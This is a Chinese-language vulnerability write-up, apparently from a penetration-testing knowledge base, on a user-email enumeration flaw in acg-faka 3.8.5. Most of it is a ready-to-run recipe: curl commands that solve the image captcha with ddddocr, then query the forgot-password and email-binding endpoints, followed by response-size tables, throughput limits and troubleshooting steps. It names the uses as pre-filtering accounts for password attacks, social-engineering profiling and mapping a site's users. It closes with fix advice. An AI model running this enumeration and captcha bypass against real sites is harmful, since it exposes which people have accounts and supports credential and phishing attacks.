# acg-faka（异次元发卡）3.8.5 用户库邮箱存在性 oracle：匿名面 + 会话面双档

> 实测实例：`https://<TARGET>`（acg-faka 3.8.5，PHP；同一实例也可换另一域名访问，两个域名共用同一用户库与会话表）。
> 同目标后台侧另有「/admin/api/authentication/login 图形码 OCR + 管理员邮箱枚举」条目（code: `acgfaka-admin-login-captcha-ocr-bypass-email-enum`）——**别混淆**：那条打的是管理端、这条打的是普通用户库，两条互不依赖。
> 本条增量：首次证明**用户侧**找回/绑定两个入口的文案可稳定区分「邮箱是否已注册」，且匿名面零凭据可用。

---

## 0. 一句话判据

| 面 | 请求 | 未注册 | 已注册 |
|---|---|---|---|
| ① 匿名 | `POST /user/api/authentication/emailForgetCaptcha` | `200 / 43B`「该邮箱没有被注册」（≈0.4s） | `200 / 52B`「验证码发送成功」（≈4s，真实发信） |
| ② 会话 | `POST /user/api/security/emailBindNew` | `200 / 52B`「验证码发送成功」 | `200 / 46B`「该邮箱已被他人绑定」 |

**两面的 52B「验证码发送成功」逐字节同一 md5** —— 两个不同 action、不同鉴权层级落到同一代码分支，这是排除「边缘/WAF 统一伪造响应」的决定性证据。

---

## 1. 指纹（先确认是 acg-faka）

- Cookie：`ACG-SHOP`（会话，51 位）；会话面另有 `USER_SESSION`
- 路由形态：`/user/api/<Controller>/<action>`（驼峰 action），如 `authentication/emailForgetCaptcha`、`security/emailBindNew`
- 页面：`/user/authentication/login`、`/user/authentication/emailForget`、`/user/security/emailBind`
- 验证码统一在 `/user/captcha/image?action=<actionName>`，`image/png`，**50x24 RGBA 四位数字**、无干扰线
- 后台入口 `/admin/` → 302 `/admin/authentication/login`（用于版本/家族确认，本条不用它）

---

## 2. 源码判据（0 请求，先看代码可省一半验证）

acg-faka 3.8.5（本地 tag）：

```php
// app/Controller/User/Api/Authentication.php:221-240  emailForgetCaptcha
if ($this->request->get('forget_type') != 0) return '该功能暂不可用';
Captcha::check(...);                      // 先过图码
Validation::email($email);
$user = User::query()->where('email', $email)->first();
if (!$user) throw new ...('该邮箱没有被注册');   // ← 未注册分支，在限流之前
// 命中后才进 emailCaptcha()：Throttle + 真实发信

// app/Controller/User/Api/Security.php:326-349  emailBindNew
Captcha::check(...);
Validation::email($email);
$user = User::query()->where('email', $email)->first();
if ($user) throw new ...('该邮箱已被他人绑定');   // ← 已注册分支，在限流之前
// 未命中的才走 sendcode 限流 + 发信
```

要点：
- 两条**存在性 SQL 都在 Throttle 之前** ⇒ 判「不存在」零额度消耗，判「已存在」才消耗发信配额。
- 绑定面的判定**只查全库存在性、不排除本人**，所以本人邮箱也会回「已被他人绑定」——这点可以用来验证「我的账号确实在这个用户库里」。
- 文案由两个不同分支 `throw`，不是统一错误包装。

---

## 3. 前置条件

| 项 | 面①（匿名） | 面②（会话） |
|---|---|---|
| 凭据 | **零** Cookie、零账号 | 一个有效普通用户 `USER_SESSION`（uid + exp 未过期） |
| Host/Referer | 只需站点可达 | **必须同域**：Host 与 Referer 同为 `<TARGET>`（换域名访问时两者一起换），否则回落 `63B`「当前页面会话失效」 |
| 通道 | 直连：`curl --noproxy '*'` 或 python `http.client` / `requests(trust_env=False)`。走 mitm 代理对该域常出 TLS 异常 = 全阴性假结论 |
| 节奏 | 串行 ≥5s，零并发 | 同左 |
| 图码 | 每次 POST **前**重取（单次有效，POST 后即销毁） | 同左 |

> 取图与提交必须在**同一个 cookie jar / 同一个 Session** 内；换 jar 提交 → 恒回「验证码错误」。

---

## 4. 面①：匿名 emailForgetCaptcha（主力，零门槛）

### 4.1 取图 + 识别

```bash
H='https://<TARGET>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sS -k --noproxy '*' -c cj.txt \
  -H "User-Agent: $UA" \
  -H 'Accept: application/json, text/plain, */*' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H "Referer: $H/user/authentication/emailForget" \
  "$H/user/captcha/image?action=emailForgetCaptcha" -o cap.png
# 期望 200 / image/png / 约 1.5~1.6KB / 50x24

CODE=$(python3 -c "import ddddocr;print(ddddocr.DdddOcr(show_ad=False).classification(open('cap.png','rb').read()))")
CODE=$(echo "$CODE" | tr -cd '0-9')   # 只留数字，长度必须 = 4，否则重取图
```

### 4.2 提交（已注册自控邮箱做阳性对照）

```bash
curl -sS -k --noproxy '*' -b cj.txt \
  -H "User-Agent: $UA" \
  -H 'Content-Type: application/x-www-form-urlencoded; charset=UTF-8' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H "Referer: $H/user/authentication/emailForget" \
  --data "captcha=$CODE&email=<自控已注册邮箱>" \
  -w '\n[%{http_code} %{size_download}B %{time_total}s]\n' \
  "$H/user/api/authentication/emailForgetCaptcha"
```

实测（本实例，md5 前 12 位）：

```
已注册  200 / 52B / md5 063da461c9ea / 4.415s   {"code":200,"msg":"验证码发送成功","data":[]}
未注册  200 / 43B / md5 19a24515c81c / 0.413s   {"code":0,"msg":"该邮箱没有被注册"}
```

### 4.3 重取图 → 提交不存在邮箱（阴性档）

必须**先重取一张新图**，否则第二发恒回「验证码错误」。

```bash
# 重取 → 识别 → POST email=<不存在邮箱>
# 期望 200 / 43B / {"code":0,"msg":"该邮箱没有被注册"}
```

**三轴同时可分**：字节数（52 vs 43）、md5、msg 逐字对应源码两个分支；附加时序轴（4.4s vs 0.4s，前者真的连了 SMTP）。时序轴仅作辅证，主判据用字节数/msg。

---

## 5. 面②：会话 emailBindNew（交叉印证，非必需）

```bash
# 取图（action 必须换）
curl -sS -k --noproxy '*' -b cj.txt \
  -H "User-Agent: $UA" \
  -H "Referer: $H/user/security/emailBind" \
  "$H/user/captcha/image?action=emailBindNew" -o cap2.png

# 提交（Cookie 里必须同时有 ACG-SHOP 与 USER_SESSION）
curl -sS -k --noproxy '*' -b 'ACG-SHOP=<会话>; USER_SESSION=<uid=...&exp=...>' \
  -H "User-Agent: $UA" \
  -H 'Content-Type: application/x-www-form-urlencoded; charset=UTF-8' \
  -H "Referer: $H/user/security/emailBind" \
  --data "captcha=$CODE2&email=<目标邮箱>" \
  -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/user/api/security/emailBindNew"
```

实测：

```
已注册  200 / 46B / md5 413b1b9bdf7f   {"code":0,"msg":"该邮箱已被他人绑定"}
未注册  200 / 52B / md5 063da461c9ea   {"code":200,"msg":"验证码发送成功","data":[]}
```

⚠️ **面②的 52B md5 与面①已注册档的 52B md5 完全相同**。这不是巧合，是同一段「发码成功」代码路径。若你复现时两面 md5 不一致，说明该实例已改版，按第 8 节判失败。

---

## 6. 图码识别细节（决定成败）

- 50x24 四位数字、干净无干扰线；`ddddocr` 默认模型即可，也可用 4 位数模板匹配变体。
- 实测 4 张图识别置信度 0.656 / 0.667 / 0.678 / 0.792，**4/4 全部被服务端接受**，未出现一次「验证码错误」。
- 识别结果做数字白名单过滤（`tr -cd '0-9'` / `re.sub(r'\D','',s)`），空或长度≠4 直接重取，别浪费提交次数。
- 每次 POST 后图码立即销毁，**下一发必须重新取图**。

---

## 7. 放大器与限流（写报告时别夸大）

- 存在性判定 **先于** Throttle ⇒ 判「不存在」不消耗任何配额。
- 判「已存在」前 10 次（`sendcode:ip` 10/600s）回「验证码发送成功」，超出后回第三档「验证码发送过于频繁，请稍后再试」——**第三档文案仍与「该邮箱没有被注册」不同，oracle 在限流生效后依然成立**。
- 真正的吞吐上限是 `/user/captcha/image` 的 `captcha:ip 100/60s`，约 **100 次判定/分钟/出口 IP**。
- 纪律：仍是串行、低速率点值抽样；不要跑字典式全量枚举。

---

## 8. 判据表与失败原因（照这个排查）

| 现象 | 含义 / 处置 |
|---|---|
| POST 恒回「验证码错误」 | ① 取图与提交不在同一 cookie jar（最常见）；② 用了上一发的旧图码；③ OCR 结果含非数字/长度不对；④ 图码已过期 |
| 面② 回 `63B`「当前页面会话失效」 | Host 与 Referer 不同域，或 `USER_SESSION` 过期/无效 |
| 已注册回 43B「该邮箱没有被注册」（镜像反转） | 判据不成立，该版本文案逻辑已改，本条不适用 |
| 两档**同长度同 md5** | oracle 不成立（已被统一文案化），降级为「无结论」 |
| 42x/5xx 或空包 | 走了 mitm 代理；改 `--noproxy '*'` 或 `requests(trust_env=False)` |
| 43B 档却耗时 4s+ | 说明该站仍发信后才报错，属弱化但仍可判；以字节数/msg 为准，别用纯时序 |
| 取图 404 / 200 但非 PNG | `action` 名拼错（大小写敏感：`emailForgetCaptcha` / `emailBindNew`），或该实例关闭了该功能（源码 `forget_type != 0`） |

---

## 9. 影响与定级

- **匿名**即可把「任意邮箱是否已在本站注册」变成一次 HTTP 往返的布尔查询：无需账号、无需登录、无需先发信。
- 用途：弱凭据验证的前置筛选（先确认邮箱有效再打口令，省预算）、社工画像（确认目标是否该站用户）、账号规模测绘。
- 定 medium：只泄露「存在性」这一比特，不泄露密码、订单或余额；但配合同主体后台登录面的管理员邮箱枚举，构成两条互补的邮箱枚举面。

---

## 10. 修复建议

1. 两条路由统一返回同一句中性文案（如「如果该邮箱已注册，我们已发送邮件」），并统一响应长度与耗时。
2. 把存在性检查**移到限流之后**，或对「不存在」分支加同等成本的假延迟，消除时序差。
3. 发信异步化（入队后立即返回），避免真发信分支带出 4s 级时序特征。
4. 绑定面判定排除本人：`where('email',$email)->where('id','<>',$uid)`，同时保持文案中性。